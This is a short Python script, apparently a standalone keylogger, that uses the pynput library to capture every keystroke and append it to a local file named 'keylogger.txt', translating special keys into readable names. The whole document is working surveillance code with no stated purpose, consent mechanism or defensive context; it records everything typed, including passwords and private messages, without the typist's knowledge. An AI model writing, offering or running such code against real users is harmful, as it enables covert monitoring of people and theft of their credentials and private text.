import pynput.keyboard as ip
def on_press(key):
    with open("keylogger.txt","a") as fl:
        try:
            fl.write(str(key.char))
        except(AttributeError):
            if str(key)=="Key.space":
                fl.write(" ")
            else:
                x=str(key)
                index=x.index(".")
                x="'"+x[index+1:]+"'"
                fl.write(x)
with ip.Listener(on_press=on_press) as listener:
    listener.join()
